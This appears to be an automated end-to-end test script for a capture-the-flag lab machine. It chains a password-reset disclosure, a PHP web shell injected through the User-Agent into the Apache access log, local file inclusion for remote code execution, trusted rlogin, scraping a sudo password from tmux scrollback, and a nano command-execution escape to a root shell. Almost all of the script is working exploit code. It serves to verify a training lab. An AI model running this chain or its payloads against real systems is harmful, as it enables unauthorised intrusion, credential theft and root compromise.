#!/usr/bin/env python3
import http.cookiejar
import json
import os
import re
import shlex
import subprocess
import time
import urllib.parse
import urllib.request
from pathlib import Path

import pexpect

BASE = os.environ.get("RESET_BASE_URL", "http://reset")
ROOT = Path(__file__).resolve().parent
FLAGS = json.loads((ROOT / "flags.json").read_text(encoding="utf-8"))["flags"]
cookies = http.cookiejar.CookieJar()
client = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cookies))


def request(path="/", data=None, headers=None):
    body = urllib.parse.urlencode(data).encode() if data is not None else None
    req = urllib.request.Request(BASE + path, data=body, headers=headers or {})
    with client.open(req, timeout=12) as response:
        return response.read().decode("utf-8", "replace")


def require(condition, message):
    if not condition:
        raise AssertionError(message)


login_page = request("/")
require("Admin Login" in login_page, "Admin Login page did not load")
reset = json.loads(request("/reset_password.php", {"username": "admin"}))
password = reset.get("new_password", "")
require(re.fullmatch(r"[0-9a-f]{8}", password) is not None,
        "reset endpoint did not disclose an eight-character hexadecimal password")
require(bool(reset.get("timestamp")), "reset endpoint omitted its timestamp")

dashboard = request("/index.php", {"username": "admin", "password": password})
if "Admin Dashboard" not in dashboard:
    dashboard = request("/dashboard.php")
require("Admin Dashboard" in dashboard, "recovered password did not authenticate")
require(FLAGS["web"] in dashboard, "dashboard did not expose the teaching Web Flag")

php_payload = "<?php echo shell_exec($_REQUEST['cmd']); ?>"
request("/", headers={"User-Agent": "Reset-E2E " + php_payload})
whoami = request("/dashboard.php", {
    "file": "/var/log/apache2/access.log",
    "cmd": "whoami"
})
require("www-data" in whoami, "access-log include did not execute as www-data")

user_result = request("/dashboard.php", {
    "file": "/var/log/apache2/access.log",
    "cmd": "cat /home/sadm/user.txt"
})
require(FLAGS["user"] in user_result, "www-data could not read the exact User Flag")

root_probe = request("/dashboard.php", {
    "file": "/var/log/apache2/access.log",
    "cmd": "cat /root/root_279e22f8.txt 2>&1"
})
require("Permission denied" in root_probe and FLAGS["root"] not in root_probe,
        "www-data crossed the Root Flag permission boundary")

local_user = subprocess.run(
    ["id", "sadm"], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL
)
require(local_user.returncode == 0, "attacker image is missing its local sadm account")

env = os.environ.copy()
env.update({"TERM": "xterm", "HOME": "/home/sadm", "USER": "sadm", "LOGNAME": "sadm"})
child = pexpect.spawn(
    "su -s /bin/bash -c 'rlogin -p 513 -l sadm reset' sadm",
    encoding="utf-8",
    timeout=30,
    env=env
)
try:
    prompt = r"sadm@reset:[^\r\n]*[$#] "
    result = child.expect([prompt, r"Password:", r"Permission denied", pexpect.EOF, pexpect.TIMEOUT])
    if result != 0:
        before = child.before[-1200:] if isinstance(child.before, str) else repr(child.before)
        after = str(child.after)
        raise AssertionError(
            f"trusted rlogin did not provide a passwordless sadm shell "
            f"(expect_index={result}, before={before!r}, after={after!r})"
        )

    # Nano uses the alternate screen. Suspend it so the primary shell's
    # tmux history, including the original sudo command, becomes capturable.
    child.sendline(
        "tmux send-keys -t sadm_session C-t; sleep 0.2; "
        "tmux send-keys -t sadm_session C-z; sleep 0.2; "
        "tmux display-message -p -t sadm_session '#{pane_current_command}'"
    )
    child.expect(prompt, timeout=12)
    pane_command = child.before
    require(
        re.search(r"\b(bash|sh)\b", pane_command) is not None,
        f"nano did not suspend to the shell; pane command output={pane_command[-500:]!r}"
    )
    child.sendline(
        "tmux capture-pane -p -S -1000 -t sadm_session; "
        "printf '\\n__RESET_TMUX_CAPTURE_END__\\n'"
    )
    child.expect(r"__RESET_TMUX_CAPTURE_END__", timeout=12)
    pane = child.before
    child.expect(prompt)
    pane_text = re.sub(r"\s+", " ", pane.replace("\\x00", " "))
    match = re.search(
        r"echo\s+['\"]?([A-Za-z0-9]+)['\"]?\s+\|\s+sudo\s+-S\s+-p\s+['\"]{2}\s+-v\s+&&\s+sudo\s+-n\s+/usr/bin/nano\s+/etc/firewall\.sh",
        pane_text
    )
    if match is None:
        diagnostic_lines = [
            re.sub(r"(echo\s+)[A-Za-z0-9]+", r"\1[REDACTED]", line)
            for line in pane.splitlines()
            if any(marker in line for marker in ("echo", "sudo", "nano", "sadm_session"))
        ]
        raise AssertionError(
            "tmux scrollback did not expose the sudo nano password; "
            f"pane markers: {diagnostic_lines[-20:]!r}"
        )
    sadm_password = match.group(1)

    # Resume the original root-owned nano process after reading its shell history.
    child.sendline("tmux send-keys -t sadm_session fg C-m")
    child.expect(prompt, timeout=12)

    # Verify the recovered credential and the exact sudo allowance.
    child.sendline("sudo -l")
    result = child.expect([r"\[sudo\] password for sadm:", prompt, pexpect.EOF, pexpect.TIMEOUT], timeout=12)
    if result == 0:
        child.sendline(sadm_password)
        child.expect(prompt, timeout=12)
    elif result != 1:
        raise AssertionError(f"sudo -l did not return a prompt (expect_index={result}, output={child.before[-800:]!r})")
    sudo_output = child.before
    require("nano /etc/firewall.sh" in sudo_output, "recovered sadm password did not authorize nano /etc/firewall.sh")

    # The original tmux pane is already running nano as root. Verify the
    # process identity, then use that exact editor to read the Root Flag.
    child.sendline(
        "ps -eo uid=,comm= | awk '$2 == \"nano\" && $1 == \"0\" "
        "{ print \"__RESET_ROOT_NANO__\"; found=1 } END { if (!found) exit 1 }'; "
        "printf '__RESET_NANO_CHECK_END__'"
    )
    child.expect(r"__RESET_NANO_CHECK_END__", timeout=12)
    require("__RESET_ROOT_NANO__" in child.before, "tmux nano process is not running as UID 0")
    child.expect(prompt)

    # Nano GTFO: Ctrl+R opens Read File; Ctrl+X switches to Execute Command.
    child.sendline("tmux send-keys -t sadm_session C-r")
    child.expect(prompt, timeout=12)
    file_prompt = False
    for _ in range(20):
        child.sendline("tmux capture-pane -p -t sadm_session")
        child.expect(prompt, timeout=12)
        pane = child.before
        if "File to insert" in pane:
            file_prompt = True
            break
        time.sleep(0.2)
    require(file_prompt, "root nano did not open the Read File prompt")

    child.sendline("tmux send-keys -t sadm_session C-x")
    child.expect(prompt, timeout=12)
    command_prompt = False
    for _ in range(20):
        child.sendline("tmux capture-pane -p -t sadm_session")
        child.expect(prompt, timeout=12)
        pane = child.before
        if "Command to execute:" in pane:
            command_prompt = True
            break
        time.sleep(0.2)
    require(command_prompt, "Ctrl+R followed by Ctrl+X did not open Nano's Execute Command prompt")

    # Keep the original Nano escape command: it must create a shell inside
    # the root-owned tmux pane, not merely read a protected file in Nano.
    child.sendline(
        "tmux send-keys -t sadm_session "
        + shlex.quote("reset; sh 1>&0 2>&0")
        + " C-m"
    )
    child.expect(prompt, timeout=12)
    time.sleep(0.8)

    child.sendline("tmux display-message -p -t sadm_session '#{pane_current_command}'")
    child.expect(prompt, timeout=12)
    shell_command = child.before
    require(
        re.search(r"\b(sh|dash|bash)\b", shell_command) is not None,
        f"Nano command execution did not leave an interactive shell in the tmux pane: {shell_command[-500:]!r}"
    )

    root_probe = (
        "printf '__RESET_ROOT_UID__'; id -u; "
        "printf '__RESET_ROOT_FLAG__'; cat /root/root_279e22f8.txt; "
        "printf '__RESET_ROOT_E2E_END__'"
    )
    child.sendline(
        "tmux send-keys -t sadm_session "
        + shlex.quote(root_probe)
        + " C-m"
    )
    child.expect(prompt, timeout=12)

    root_verified = False
    for _ in range(30):
        child.sendline("tmux capture-pane -p -S -1000 -t sadm_session")
        child.expect(prompt, timeout=12)
        pane = child.before
        if "__RESET_ROOT_E2E_END__" in pane:
            root_verified = (
                "__RESET_ROOT_UID__0" in pane
                and FLAGS["root"] in pane
            )
            break
        time.sleep(0.2)
    require(
        root_verified,
        "interactive Nano shell did not return UID 0 and the exact Root Flag"
    )

finally:
    try:
        child.close(force=True)
    except Exception:
        pass

print("PASS: password reset -> admin dashboard/Web Flag -> access-log LFI/RCE -> www-data/User Flag -> trusted rlogin -> tmux password -> sudo nano command execution -> Root Flag.")
